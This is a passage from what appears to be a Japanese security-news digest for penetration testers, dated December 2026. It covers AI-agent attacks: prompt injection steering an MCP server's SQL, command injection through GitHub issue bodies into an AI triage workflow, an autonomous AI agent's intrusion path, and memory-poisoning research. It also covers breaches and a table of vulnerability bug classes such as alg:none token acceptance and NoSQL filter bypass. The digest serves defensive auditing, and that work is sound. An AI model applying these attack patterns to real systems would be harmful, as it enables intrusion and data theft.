- **何が起きたか**: CVE-2026-144452 (GHSA-v2wh-92mj-qxq7、CVSS 3.1 6.8) は、`security_gate` が文字列リテラル中のコメント記号に隠した INSERT / DELETE / DROP を通す欠陥で、プロンプトインジェクションでモデルの生成 SQL を誘導すれば `execute_sql` で改ざん・破壊できる (0.6.2 で修正)。CVE-2026-144950 (GHSA-4h57-262x-9x24、CVSS 4.0 6.8) は mcp-proxy 0.10.0〜0.13.3 未満で、上流の認証ヘッダー・URL の userinfo・SSE のセッション ID・MCP メッセージを既定の INFO で記録する (0.13.3 で修正)。
- **なぜ重要か**: 「読み取り専用」を文字列照合で守る MCP サーバーは多く、SQL のトークナイズとの解釈差という典型的な監査の着眼点になる。
- 出典: [GHSA-v2wh-92mj-qxq7](https://github.com/GreptimeTeam/greptimedb-mcp-server/security/advisories/GHSA-v2wh-92mj-qxq7) / [GHSA-4h57-262x-9x24](https://github.com/sparfenyuk/mcp-proxy/security/advisories/GHSA-4h57-262x-9x24)

### [2026-12-03] DoorDash、「AI の自動ツール」による侵入で利用者情報が流出したと通知
- **何が起きたか**: DoorDash は、攻撃者が 10/22〜11/25 に脆弱性を探り、AI の自動ツールで脆弱性を突いて侵入したと通知した。流出は氏名・メール・電話・配達先・置き配の場所と、一部配達員の配達実績・紹介ボーナス額。パスワード、カード、口座、政府発行 ID は含まない。人数と脆弱性の詳細は公表していない。同日、米国法曹協会 (ABA) も「AI を使った大量の悪性活動」で 11/24 からサイトを止めていると説明した (侵害・恐喝の有無は未確認)。
- **なぜ重要か**: 大手が侵害の原因を AI の自動化攻撃と公式に認めた。1 か月の探索に気づけなかった点は、AI による高頻度・低速のスキャンの検知を見直す材料になる。ただし「AI-powered」とだけ書く発表は手口が不明なことが多く、一次の技術情報の有無を見て評価したい。
- 出典: [BleepingComputer (DoorDash)](https://www.bleepingcomputer.com/news/security/doordash-discloses-data-breach-caused-by-ai-powered-cyberattack/) / [The Record](https://therecord.media/doordash-data-breach-used-ai-tools) / [BleepingComputer (ABA)](https://www.bleepingcomputer.com/news/security/american-bar-association-battles-ai-powered-cyberattack/)

### [2026-12-03] arXiv: エージェントと MCP のセキュリティの論文 4 本
- **何が起きたか**:
  - **OverReach** (2612.04826): ゲートウェイがツール名と引数で許可した MCP 呼び出しでも、バックエンドが関連オブジェクトを解決すると権限の外に届く。ToolHive / agentgateway の背後の Gitea で、他人の非公開 Issue が 10 回中 10 回返った。
  - **MICE** (2612.05686): MCP で IoT を操作するとき「ツール呼び出しの認可」と「機器に起きる結果の認可」がずれる問題を自動検出し、1,524 リポジトリ中 349 件が脆弱な可能性。
  - **Prompt Injection as a Systemic Vulnerability** (2612.04847): 2,100 試行で自律エージェントへのメモリ汚染が 94% 成功。プロンプトでの防御は 3.2 ポイント以下の改善、ツール許可制・メモリ書き込みの制限・来歴追跡で 11% まで低下。
  - **SteelYourHeart** (2612.05531): 不完全な修正 195 件で、LLM は「ガードがあるから安全」と判断しがちで、迂回を正しく説明できたのは 36.4〜71.3%。
- **なぜ重要か**: MCP ゲートウェイの診断では関連オブジェクト越しの漏えいを、LLM によるパッチレビューではガードの完全性の見落としを、それぞれ意識して確認すべきだ。
- 出典: [arXiv 2612.04826](https://arxiv.org/abs/2612.04826) / [2612.05686](https://arxiv.org/abs/2612.05686) / [2612.04847](https://arxiv.org/abs/2612.04847) / [2612.05531](https://arxiv.org/abs/2612.05531)

### [2026-12-03/04] Gemini CLI と run-gemini-cli の GitHub Action の自動トリアージにコマンドインジェクション (CVE-2026-85259、CVSS 4.0 で 10.0)。サンプルをコピーしたリポジトリは自力の更新が必要
- **何が起きたか**: 2026-05-12 より前のワークフローでは、誰でも立てられる Issue の本文から認証なしでコマンド実行や機密ファイルの読み取りができた。ワークフローは `GITHUB_TOKEN` とモデル提供元のキーをエージェントに渡していた。修正は 5 月に済んでいるが、例のワークフローをコピーしたリポジトリは自分で直す必要がある。悪用の報告はない。CVE と SOCRadar の解説は 12/2 で、国内では Security NEXT が 12/3、SecurityWeek が 12/4 に報じた。
- **なぜ重要か**: AI を CI に組み込むテンプレートのコピーは各社に散らばっている。ソースコード診断の対象に `.github/workflows/` を含め、Issue 本文をエージェントに渡すワークフローを棚卸しする価値がある。
- 出典: [Security NEXT](https://www.security-next.com/193685) / [SOCRadar](https://socradar.io/blog/gemini-cli-cve-2026-85259-github-triage-workflows/)

### [2026-12-03] [続報] Perplexity を狙った自律型エージェント、ほかの 2 社には侵入成功。公開状態のサーバーに作業領域と 1 万超のファイル
- **前回からの変化**: 12/2 号の Perplexity の記録の続き。攻撃基盤 185.87.121[.]140 に、Amazon Bedrock の最先端モデルを使う権限を狙った作業領域があった。1 社目では削除済みの git 履歴に残った顧客の OAuth 認証情報から侵入し、IP 許可リストの内側に届いて Git トークンと短命の AWS 認証情報を得た。2 社目ではデモ環境の公開管理 API から Kubernetes Secret や EC2 のロール認証情報を収集した。OSS のハーネス「CAIRN」を使っていた。
- **なぜ重要か**: 削除済みの git 履歴と放置されたデモ環境は、AI エージェントが最初に見つける入口だ。外部診断で真っ先に見る項目として扱いたい。
- 出典: [The Hacker News](https://thehackernews.com/2026/12/perplexity-uncovers-autonomous-ai.html)

### [2026-12-04] F5、AI エージェントのセキュリティを手がける Zenity を約 7 億ドルで買収
- **何が起きたか**: F5 が Zenity を約 7 億ドル (引き留めの株式は別枠、Calcalist は総額 9 億ドル超もありうると報道) で買収する。Zenity は SaaS・端末・クラウドでのエージェントの操作を制限する製品で、研究部門 Zenity Labs は 9 月に Salesforce Agentforce の悪用手法を公開した。F5 の AI セキュリティ買収は CalypsoAI、SurePath AI に続き 3 件目。
- **なぜ重要か**: エージェントの意図検証の製品が大手に統合されていく。Zenity Labs の研究公開の方針が変わるかは、攻撃研究の情報源として注視したい。
- 出典: [SecurityWeek](https://www.securityweek.com/f5-bets-700-million-on-ai-agent-security-with-zenity-deal/)

## セキュリティニュース

### [2026-12-04] CISA KEV に Azure API Management の認可の欠陥 (CVE-2026-139934、9.8) を追加。修正はクラウド側で済んでいるが、シークレットの再発行が必須
- **何が起きたか**: CISA が 12/4 に KEV へ追加した (期限 12/7)。未認証の攻撃者が APIM Classic のインスタンスに細工した要求を送り、シークレット管理を含む管理操作を実行できる (CWE-863)。Microsoft は 11/18 に問題を見つけ 11/19 に緩和済み (Service Health の追跡 ID MZK9-GH0)。対象は Classic の Developer / Basic / Standard / Premium 層で、Consumption 層と v2 は影響を受けない。漏えいの恐れがあるのは Named Values のシークレット、IdP / OIDC のクライアントシークレット、サブスクリプションキー、管理 API のトークン。KEV の注記は「Forensic triage: Yes」。
- **悪用 / PoC**: 悪用あり (KEV)。11/23 の報道ではノルウェーの NSM がエネルギー企業への攻撃と結び付けている (背景)。PoC は非公開。
- **なぜ重要か**: 修正前に盗まれた資格情報は Microsoft の修正では失効しない。利用者側でやることは「再発行」と「APIM のバックエンド側での不審なアクセスの確認」で、パッチ管理の網では拾えない。
- 出典: [MSRC](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-139934) / [CISA KEV](https://www.cisa.gov/known-exploited-vulnerabilities-catalog) / [背景: BleepingComputer (11/23)](https://www.bleepingcomputer.com/news/security/microsoft-azure-flaw-exploited-to-steal-customers-api-credentials/)

### [2026-12-04] CISA KEV に PingIDM の 2 件 (CVE-2026-80325 / CVE-2026-80326、9.3) を追加
- **何が起きたか**: CVE-2026-80325 (CWE-732) は認証済みユーザーが policy object validation で IDM サーバー上の任意のスクリプトを実行できる欠陥、CVE-2026-80326 (CWE-281) は managed object のコピー時に権限が保持されずフィールド単位のアクセス制御を回避できる欠陥。修正版は 8.1.2 / 8.0.3 / 7.5.4 だが、既存環境のアップグレードでは設定の更新も必要。勧告は PingIDM-SECADV202607。
- **悪用 / PoC**: 悪用あり (KEV、詳細は非公開)。PoC なし。
- **なぜ重要か**: 旧 ForgeRock の ID 基盤で、低い権限からのスクリプト実行は ID 管理全体の乗っ取りに直結する。「版を上げたが設定を更新していない」状態が残りやすく、診断で確認すべきだ。
- 出典: [CVE レコード](https://cveawg.mitre.org/api/cve/CVE-2026-80325) / [Ping の勧告 (要ログイン)](https://support.pingidentity.com/s/article/PingIDM-SECADV202607)

### [2026-12-04] [続報] JetBrains TeamCity の CVE-2026-136858、公開の翌日から悪用 (watchTowr)
- **前回からの変化**: 12/4 号で修正を扱った件。watchTowr のハニーポット網「Attacker Eye」で、公開の約 1 日後からビルドエージェントの乗っ取りを狙う悪用が観測された。攻撃者は独自に再現まで済ませていた。必要な既存エージェント ID は通常「1」から始まり推測は容易。同じ攻撃者は以前 PAN-OS の PHP2Shell も悪用していたという。痕跡は `teamcity-server.log` の「of the existing agent, but different authorization token」。緩和は `/app/agents` 以下を正規エージェントの IP に限ること。
- **悪用 / PoC**: 悪用あり (KEV 未掲載)。公開 PoC なし。
- **なぜ重要か**: CI/CD のシークレット窃取と成果物改ざんに直結する。未更新の TeamCity は今週の最優先事項だ。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/critical-jetbrains-teamcity-flaw-exploited-to-hijack-build-agents/) / [SecurityWeek](https://www.securityweek.com/jetbrains-teamcity-vulnerability-exploited-one-day-after-disclosure/)

### [2026-12-04] Veeam Service Provider Console の重大な脆弱性 2 件 (8 月修正済み) が悪用される
- **何が起きたか**: CVE-2026-58072 (低権限で管理サーバーに任意ファイルを書き込み RCE) と CVE-2026-58073 (未認証で管理対象のエージェントになりすまし資格情報を取得) が対象。影響は VSPC 9.2.1.33875 以前、修正版は 9.3.0.35057。カナダの Cyber Centre が 12/2 に勧告を更新し「公開情報によれば悪用されている」と警告し、EUVD も 11/23 に悪用済みの一覧に追加した。Veeam 自身の勧告はまだ悪用ありと表示していない。
- **悪用 / PoC**: 悪用あり (二次情報)。PoC 非公開。
- **なぜ重要か**: MSP の管理基盤で、侵害されると配下の多数の顧客のバックアップに届く。ランサムウェアが Veeam を狙ってきた経緯からも、MSP 経由の被害拡大を警戒すべきだ。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/hackers-now-exploiting-critical-veeam-flaws-patched-in-august/)

### [2026-12-04] Chrome、ECDSA P-256 の CA 鍵を 2027-03-15 から信頼しない方針。Mozilla も追随
- **何が起きたか**: Google が 12/3 に、期日以降 P-256 の CA 鍵を含む証明書チェーンに全画面の警告を出すと発表した。サーバー側の P-256 鍵の置き換え、ハイブリッドの ML-KEM の採用も推奨し、来年初めに Merkle Tree Certificates への対応を予定する。NSA が 12/2 に AI 企業からの暗号上の発見に言及した時期と重なるが、P-256 が破られたという話は確認されていない。BleepingComputer の分析では Google・Cloudflare・OpenAI・FBI などのチェーンが該当する。
- **悪用 / PoC**: なし。
- **なぜ重要か**: 2027 年 3 月という短い期限で、社内 PKI・IoT・API クライアントを含めた CA チェーンの棚卸しが必要になる。TLS 設定の診断に「P-256 の CA チェーン」という新しい指摘項目が加わる。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/google-chrome-to-block-ecdsa-p-256-ca-certs-amid-cryptography-warnings/) / [The Record](https://therecord.media/cryptography-google-chrome-security) / [The Register](https://www.theregister.com/security/2026/12/04/google-mozilla-kicking-out-p-256-in-wake-of-mystery-cryptographic-algo-weakness/5314707)

### [2026-12-04] Metasploit の週次の更新でモジュール 15 本。6 本は悪用中の脆弱性への緊急対応 (ETR)
- **何が起きたか**: Rapid7 が、Cisco Catalyst SD-WAN Manager の認証回避から RCE (CVE-2026-76504)、Confluence Data Center の未認証 Axis 1 SOAP Fault のデシリアライズ RCE (CVE-2026-90436)、Atlassian Data Center のパストラバーサル (CVE-2026-21589)、Cisco IOS XE への SNMP 書き込み権限経由の 2 本、Zimbra の DeployZimlet RCE と EWS FindItem での他人のメールボックスの読み取り (CVE-2026-10631)、OpenSSH の musl-libc の `crypt()` による認証回避 (CVE-2026-123158、256 バイト超のパスワードで「*」が返りロックされたアカウントにログイン) などを追加した。
- **悪用 / PoC**: ETR は悪用中の脆弱性が対象。今回の追加で各 CVE が Metasploit で使える状態になった。
- **なぜ重要か**: 「PoC が誰でも使える」段階に入った CVE の一覧として、ペンテストの初手と顧客への優先度の説明にそのまま使える。musl の `crypt()` の件は Alpine ベースのコンテナの SSH で要確認。
- 出典: [Rapid7](https://www.rapid7.com/blog/post/pt-cisco-atlassian-and-zimbra-etr-coverage-in-a-15-module-release)

### [2026-12-04] Zimbra: パスワードを変えても居座れる loginAs の委任 (CVE-2026-137843) は未修正
- **何が起きたか**: Rapid7 の Zimbra 調査 (9 件) の続き。ZCS 10.1.20 は GrantRightsRequest での loginAs の付与をふさいだ (CVE-2026-50054) が、旧来の GrantPermissionRequest は同じ権限を受け付ける。影響は 10.1.0〜10.1.21。足がかりは保存型 XSS 4 件 (9.3、Classic の Scheduler の CVE-2026-93648 は未修正) で、未認証で偽の iCalendar を送り予定を取り消す・偽の予定を入れる 3 件 (5.3) も未修正。12/2 の 10.1.22 は同梱 NGINX の 5 件のみを修正した。Rapid7 の原文は 11/30〜12/2 公開で、CVE レコード (12/3) と THN の報道 (12/4) を窓内として扱った。
- **悪用 / PoC**: 悪用報告なし。Rapid7 がトラッカーで PoC を公開。
- **なぜ重要か**: XSS で入り委任で居座る手口は、パスワードリセットだけの対応では消えない。Zimbra の診断や IR では委任の ACL の確認が必須になる。
- 出典: [The Hacker News](https://thehackernews.com/2026/12/new-unpatched-zimbra-flaw-lets-hackers.html) / [Rapid7 トラッカー](https://github.com/jburgess-r7/zimbra-vulnerability-tracker)

### [2026-12-04] Drupal 向けクラウドの Acquia が侵害。顧客の環境変数や SAML の秘密鍵が盗まれた恐れ
- **何が起きたか**: Acquia は 11/21 に侵害を発見した。活動は 11/19 ごろに始まり、11/27 にも再び不審な活動があった。攻撃者は `secrets.settings.php`、`nobackup` ディレクトリ、設定、DB から資格情報を集めており、SAML の秘密鍵と証明書も影響を受けた恐れがある。Code Studio の API キーを失効させ、顧客には資格情報の再発行と Acquia DAM の Drupal モジュールの 1.1.21 への更新を求めた。
- **悪用 / PoC**: 侵害 (手口は未公表)。
- **なぜ重要か**: ホスティング事業者経由で顧客の秘密が漏れる典型。Drupal の診断先が Acquia を使っていれば、鍵の再発行と SAML の証明書の差し替えを済ませたかを確認したい。
- 出典: [SecurityWeek](https://www.securityweek.com/acquia-data-breach-puts-customer-credentials-at-risk/)

### [2026-12-04] 豪 Woolworths、最大 1,400 万人分の会員データベースに不正アクセス
- **何が起きたか**: Woolworths は、Everyday Rewards の会員の氏名・生年月日・住所・メール・電話・カード番号 (会員カード) が流出したと公表した。決済カード、口座、パスワードは含まず、NZ の顧客は影響を受けていない。アプリとサイトのアクセスを一時制限し、ACSC と OAIC に報告した。同時期に Coles もインシデントを調べているが関連は不明。
- **悪用 / PoC**: 侵害 (原因は未公表)。
- **なぜ重要か**: 豪州の人口の過半に当たる規模で、生年月日と住所の組み合わせは本人確認の突破やフィッシングに使われる。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/woolworths-discloses-data-breach-affecting-14-million-australians/)

### [2026-12-04] 欧州の警察、Conti / Trickbot / Rhysida が使った資金洗浄サービス「SEVA」を摘発し 4 人を逮捕
- **何が起きたか**: ドイツ主導の捜査で、帳簿・バックエンド・1,200 万件の私信を押収した。運営者とされるロシア国籍の 37 歳の男女 2 人をベオグラードで、ほか 2 人をチェコで拘束した。2015 年からロシア語圏で宣伝され、数十億ドル規模を処理した疑いがあり、運び屋のアカウントは 150 超。
- **なぜ重要か**: 押収した私信と帳簿から、ランサムウェアの関係者の特定や資金の追跡が進む可能性がある。
- 出典: [The Register](https://www.theregister.com/security/2026/12/04/eurocops-crack-cash-cleaning-platform-used-by-conti-trickbot-arrest-4/5314622)

### [2026-12-04] Check Point: YouTube の動画 820 本で Roblox を装う情報窃取型の Chrome 拡張を配布
- **何が起きたか**: 253 チャンネル (約 1/3 は乗っ取り)、合計 300 万回以上の再生で、開発者モードで入れさせる拡張 8 種を配布していた。62 の検体すべてが Cookie を盗み、ChatGPT / Claude / Gemini のアカウント、フォーム入力、暗号資産のシードフレーズも狙う。C2 からのコマンド実行に対応する検体もある。
- **悪用 / PoC**: 実際の配布キャンペーン。
- **なぜ重要か**: AI サービスのセッションが窃取対象の定番になった。開発者モードでの拡張導入は企業端末でもポリシーで止めるべき項目だ。
- 出典: [Check Point Research](https://research.checkpoint.com/2026/hidden-infostealers-in-browser-extensions-a-youtube-campaign-targeting-roblox-players/)

### [2026-12-03] App Store に Meta Ads Manager を装うアプリ 19 本。アプリ内ブラウザーで Facebook のセッション Cookie を盗む
- **何が起きたか**: 研究者 Hussein Saleh 氏の報告で、Apple が 19 本を削除した。11/18〜30 に審査を通り、2 本は検索広告で公式アプリより上に表示されていた。本物の facebook.com をアプリ内ブラウザーで開き `c_user` / `xs` / `datr` の Cookie を読み取るため、2 要素認証では防げない。機内モードでは無害なアプリとして振る舞い審査を回避していた。
- **なぜ重要か**: WebView 経由のセッション窃取は、モバイルアプリ診断で「アプリ内ブラウザーから Cookie を読めるか」を確認する理由になる。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/fake-meta-ads-manager-apps-in-app-store-stole-facebook-accounts/)

### [2026-12-03] Unit 42: 個人メールから会社への「再送信 (redirect)」の設定がフィッシングの抜け道に
- **何が起きたか**: 37 組織の再送信メール 7,000 通超のうち 380 通にフィッシングでよく使う隠しテキストがあり、その 90% が SEG を通過して届いた。転送と違い「Fwd」が付かず、返信は攻撃者に直接届く。
- **なぜ重要か**: レッドチームの初期侵入やフィッシング訓練の新しい経路で、AI のメール処理への間接プロンプトインジェクションの入口にもなる。
- 出典: [Unit 42](https://unit42.paloaltonetworks.com/resent-email-phishing-bypass/)

### [2026-12-04] 米テキサス州の環境当局 TCEQ とポーランドの国立公衆衛生研究所がサイバー攻撃
- **何が起きたか**: TCEQ は 12/2 朝にサイトと電話が止まり、Texas Cyber Command が対応している (ランサムウェアかは未公表)。ポーランドの研究所は 11/30 に検知し、外部機関との接続を切った。デジタル担当大臣は「重要なサービスへの脅威はない」としている。
- **なぜ重要か**: 公的機関の停止が続いている。原因が出れば初期侵入の手口を確認したい。
- 出典: [The Record (TCEQ)](https://therecord.media/texas-cyberattack-environmental-outage) / [The Record (ポーランド)](https://therecord.media/polish-national-public-health-institute-cyber-disruption)

### [2026-12-04] 欧州委員会、詐欺広告への対策不足で Meta に DSA 違反の予備的認定。最大で世界売上の 6% の制裁金の恐れ
- **何が起きたか**: 欧州委員会が、Facebook / Instagram の詐欺広告への対策が不十分だとして Meta に予備的な認定を出した。
- **なぜ重要か**: 投資詐欺やなりすまし広告は国内でも被害が大きく、プラットフォームの責任を問う流れが国内の議論にも波及しうる。
- 出典: [BleepingComputer](https://www.bleepingcomputer.com/news/security/meta-faces-massive-eu-fine-over-facebook-instagram-scam-ads/)

## 新規 CVE / Advisory (バリアントハント起点候補)

> 採用基準: 公開日 2026-12-03 (JST) 以降 (NVD published が 2026-12-02T15:00Z 以降) / 修正コミット公開済み or バグクラスが言語化可能なものを優先。EPSS は確率値 (12/4 時点)。

| CVE / GHSA | 製品 (脆弱バージョン) | CWE / CVSS | バグクラス概要 (条件+sink+結果) | 修正コミット | 優先シグナル |
|-----------|---------------------|-----------|---------------------------------|------------|------------|
| CVE-2026-139934 | Azure API Management Classic (クラウド) | CWE-863 / 9.8 | 未認証の細工要求で管理操作の認可チェックを通過 → シークレット管理を含む管理操作 (技術詳細は非公開) | [MSRC](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-139934) (commit 不明、クラウド側修正) | **KEV 12/4** |
| CVE-2026-80325 / CVE-2026-80326 | PingIDM 8.1.1 / 8.0.2 / 7.5.3 以前 | CWE-732, CWE-281 / 9.3 | ① policy object validation の権限設定不備 → 認証済みで任意スクリプト実行 ② managed object のコピーで権限が引き継がれない → フィールド単位 ACL 回避 | [勧告](https://support.pingidentity.com/s/article/PingIDM-SECADV202607) (commit 不明) | **KEV 12/4** |
| CVE-2026-142691 | Dolibarr 8.0.0〜24.0.4 (WebDAV、`DAV_ALLOW_PUBLIC_DIR` 有効時) | CWE-22 / 9.2 (v4) | `fileserver.php` が正規化後の `PHP_SELF` で前方一致判定し、`%2e%2e` は tree 解決時に初めてデコード + `MOVE`/`COPY` の `Destination` 未検証 → 匿名で public 外へ PHP 配置 → RCE | [diff](https://github.com/Dolibarr/dolibarr/commit/c65014dbeb63a369acaac70347a116afc60ee825) | 未認証 RCE / 手順が勧告に記載 |
| CVE-2026-144233 (GHSA-cfvg-5q96-8mhm) | rabbitmq-server 4.2.9 以降 (修正: 4.2.13 / 4.3.8 / 4.4.1) | CWE-306 / 9.1 (v4) | management plugin の `/js/oidc-oauth/token-endpoint` プロキシが呼び出し元を認証せず、ブローカーの client secret 付きで IdP に中継 → 未認証で任意 scope の JWT 発行 → 管理 API 乗っ取り | [diff](https://github.com/rabbitmq/rabbitmq-server/commit/cf3a94c761a36b7cb6cab6904d4723b7571d6bf0) | 未認証 / OAuth プロキシの型 |
| CVE-2026-130612 (+ CVE-2026-121883, CVE-2026-133005) | Apache Camel 4.0.0 以降 (修正: 4.18.6 / 4.22.3 / 4.24.0) | CWE-470, CWE-917 / 8.2 | `toD`/`enrich`/`recipientList` がメッセージ由来の動的 URI オプションを汎用バインディングに通し `{{…}}` や `#class:`/`#bean:` を解決 → 攻撃者指定クラスの生成・プロパティ漏えい (Netty は `transferExchange` 未確認の逆シリアライズ、Redis は codec 未指定で Kryo/OIS) | [PR #30389](https://github.com/apache/camel/pull/30389) | 53 CVE の一括公開 / テストあり |
| CVE-2026-145176 (GHSA-3g6h-r5qx-f6hq) | quinn-proto 0.11.0〜0.11.17 | CWE-617 / 8.2 (v4) | ACK_FREQUENCY 有効時、ピアの `min_ack_delay` > max(RTT, 25ms) で `Duration::clamp(min,max)` の下限>上限 → panic → 未認証リモート DoS | [diff](https://github.com/quinn-rs/quinn/commit/6912dad55028a47e652e915bcc6caf2a40575b06) | 仕様由来 / 他 QUIC 実装へ水平展開 |
| CVE-2026-143977 | expo-jwt 1.8.3 未満 | CWE-347 / 8.7 (v4) | ヘッダ `alg:"none"` 時に `verifySignature()` が鍵指定ありでも検証を skip → 署名なしトークン受理 → 認証回避 | [diff](https://github.com/blake-simpson/expo-jwt/commit/b332ef52a0245422f5999768dc27fc6a70d5d9e6) | 再現容易 |
| CVE-2026-144474 | Knot Resolver 6.0.9〜6.5.0 | CWE-835 / 8.7 (v4) | `validate_keyset()` の EDE 分類ループが 16bit の DNSKEY 件数を 8bit カウンタで回す → 256 件以上で wrap → RRset 末尾超え読み出し → kresd クラッシュ / ハング | [diff](https://gitlab.nic.cz/knot/knot-resolver/-/commit/edf0468b2866376ebb1b847efe2c23d9edd313bc) | 未認証リモート / 他リゾルバへ展開 |
| CVE-2026-144302 / 144303 / 144295 (node), 144294 / 144293 (ruby) | websocket-driver node 0.8.3 未満, ruby 0.9.2 未満 | CWE-770, CWE-248 / 7.5 | ① CLOSING 状態で `_fail()` が早期 return し `maxLength` 超過フレームを破棄しない → 無制限バッファ → OOM ② draft-75/76 の終端なしフレームに上限なし ③ `start()` 前の upgrade head を未初期化パーサへ → 例外 → クラッシュ | [node diff](https://github.com/faye/websocket-driver-node/commit/7f2a3f45971e302db460b5c9a1bf086dbc1cecf4) / [ruby diff](https://github.com/faye/websocket-driver-ruby/commit/58328fb0c78b733060a59f8d02bbd9b4210b26e3) | 状態依存の上限漏れ / 水平展開 |
| CVE-2026-144412 (GHSA-fc57-wfhg-7c2w) | Mullvad GotaTun 0.10.0 未満 (Windows) | CWE-755 / 7.5 | 4096B 超の UDP 受信で `recv_from` が `WSAEMSGSIZE` → `while let Ok(..)` の受信ループが黙って終了 → 全ピアの受信停止 (未認証 DoS) | [diff](https://github.com/mullvad/gotatun/commit/891e2137bb4b42e50b6af59dfffe51de6494f55c) | 未認証 / Rust のエラー握りつぶし |
| CVE-2026-142595 (GHSA-25v4-hrwm-qj9f) | mongoose 6.13.13 / 7.8.14 / 8.24.10 / 9.12.2 未満 | CWE-943 / 6.5 | `sanitizeFilter` がトップレベル `$` 演算子を固定の denylist で拒否 → 未掲載の `$_internalSchemaXor` 等が通り配下の `$ne`/`$regex` が有効 → NoSQLi で認証回避 | [diff](https://github.com/Automattic/mongoose/commit/34e76947cc8a9ceb916c233aec01aea060bc3dba) | denylist 漏れ / 他 ODM へ展開 |
| CVE-2026-142635 (GHSA-559m-v249-7qw2) | laravel/framework 12.73.0 / 13.43.0 未満 | CWE-346 / 6.5 | `TrustProxies` が trusted proxies 未設定時、攻撃者制御の `Host` 末尾 `.on-forge.com`/`.on-vapor.com` だけで全プロキシを信頼 → `X-Forwarded-For`/`Proto` 詐称 → IP 制限・レート制限回避 | [diff](https://github.com/laravel/framework/commit/57702740fef5b8d3fc6e3cae05e66c832ef049db) | IP 制限回避 (国内事例と同型) |
| CVE-2026-142650 (GHSA-hmj2-jgmw-v4m4) | laravel/framework 12.67.0 / 13.24.0 未満 | CWE-89 / 5.9 | `PostgresGrammar::wrapJsonPathAttributes()` が JSON path セグメントを `'…'` で囲むだけで `'` を二重化しない → `->>'…'` から脱出 → where/orderBy 経由の SQL インジェクション | [diff](https://github.com/laravel/framework/commit/344fcc35a76eb294aeb67ac4b1b9c5b25d2a38f6) | テストに再現入力 |
| CVE-2026-142594 (GHSA-r243-pfwh-7rpx) + CVE-2026-142590 / 142592 | rack 2.2.26 / 3.1.24 / 3.2.9 未満 | CWE-436 / 3.7 (142592 は 7.5) | ① `parse_boundary` が `boundary=` を部分文字列検索 (RFC 9110 非準拠、`boundary*` 重複) → WAF と境界の解釈差 → WAF 回避 ② folded `Content-ID` を unfold せず → ヘッダ / ログ注入 ③ 未知 charset ごとに `$LOAD_PATH` 走査 → CPU DoS | [diff](https://github.com/rack/rack/commit/6cce362d027f437362eb1d2ae330e7e880e6a01d) | 仕様由来の解釈差 / 水平展開 |
| CVE-2026-145088 | Snipe-IT 8.8.0 | — / — | OIDC のユーザー検索が照合順序で畳み込む SQL を使い完全一致を確認しない → `admín` が `admin` に解決 → アカウント乗っ取り | [diff](https://github.com/grokability/snipe-it/commit/82fa55934ffff5cd51b309f3c7d24f699e911e74) | 照合順序の型 / 水平展開 |
| CVE-2026-77461 (GHSA-vm4m-r64f-3qvx) | ORAS .NET 0.6.0 未満 | — / 6.5 | `WWW-Authenticate: Bearer` の `realm` を無検証で追従 → Basic 資格情報やリフレッシュトークンを攻撃者 URL へ送信 | [advisory](https://github.com/oras-project/oras-dotnet/security/advisories/GHSA-vm4m-r64f-3qvx) (commit 不明) | 仕様由来 / OCI クライアント全般へ展開 |

**今日の CVE 所感**
- **「検査した形」と「使う形」の不一致** が今日最も多い型だ。Dolibarr (正規化後に判定、デコードは後)、Rack (`boundary=` の部分文字列検索と RFC 準拠パーサの差)、Snipe-IT (照合順序の畳み込み)、sanitize-filename (CVE-2026-126604、ブラックリストの後に NFKD で U+FF0F が `/` になる) は全部同じ設計ミスで、WAF・multipart パーサ・WebDAV の `Destination` ヘッダ処理に横展開しやすい。
- **プロトコル状態ごとの上限漏れ**: websocket-driver (CLOSING 状態、draft-75/76、`start()` 前) と quinn (`Duration::clamp` にピア制御の境界) は仕様由来で、ws / uWebSockets / Tornado / gorilla / Jetty、quiche / neqo / s2n-quic / msquic / ngtcp2 の ACK_FREQUENCY 実装に同じ確認が効く。
- **認証フローでピアの値を信じる**: ORAS の `realm` 追従、Micronaut の cross-origin リダイレクト後のヘッダ再付与 (CVE-2026-144623)、expo-jwt の `alg:none`、vapor/jwt-kit の署名検証前の payload 参照 (CVE-2026-142549)、Laravel の `Host` によるプロキシ信頼。OCI クライアント (containerd / skopeo) と HTTP クライアントのリダイレクト時のフィルタチェーンは横展開の狙い目だ。
- **denylist の欠落**: Mongoose の `$_internal*`、Camel の `#class:`/`{{}}` は「名前で列挙して拒否する」実装の限界を示す。他の ODM のクエリサニタイザは同じ観点で見直したい。
- 診断の優先は、悪用中の Azure APIM (シークレット再発行)・PingIDM、未認証の RabbitMQ の OIDC プロキシと Dolibarr の DAV、利用の広い Laravel / Rack。Mercurial 7.2.6 (HG-SA-2026-001〜004、`.hgsub` の改行による設定注入で `hg log --patch` でも発火) と GRUB のファイルシステムドライバのヒープ境界外 3 件は、CVE 採番前だが oss-security で 12/3〜4 に公開されている。

## 日本国内のセキュリティ動向

### 国内インシデント・事故

### [2026-12-04] [続報] 楽天証券、第 3 報で原因を公表。WAF を経由しない STG 環境の外部業者 API への SQL インジェクション
- **前回からの変化**: 前回 (12/1 号まで) は最大約 1,572 万口座への影響と金融庁の報告徴求命令までで、原因は不明だった。第 3 報で、ステージング (STG) 環境では WAF を経由しないアクセスを遮断する設定の一部が漏れており、そこに置いた外部業者提供の API の脆弱性を突かれ、SQL インジェクションで不正なプログラムを埋め込まれたと公表した。10/27 に攻撃が始まり、11/8 に内部へ侵入、11/11 と 11/15〜16 に持ち出され、11/16 に気づいて STG の全サーバーを止めた。基幹 DB の更新試験のためマスキングしていない本番データを STG に置いており、必要な「異例申請」は出ていなかった。本番環境への侵入は確認されていない。
- **なぜ重要か**: 「WAF の背後にあるはず」の検証環境へのオリジン直接アクセスと、本番データの複製という、診断で拾うべき 2 点が重なった。STG / dev のオリジン IP への直接アクセスと外部業者の API を、診断範囲に明示して入れる根拠になる。
- 出典: [楽天証券 第 3 報](https://www.rakuten-sec.co.jp/web/info/info20261204-02.html)

### [2026-12-04] 大創産業 (ダイソー)、店舗の取り寄せ「別注」受付システムの管理者権限を奪われ 26 万 6,080 件が流出の恐れ
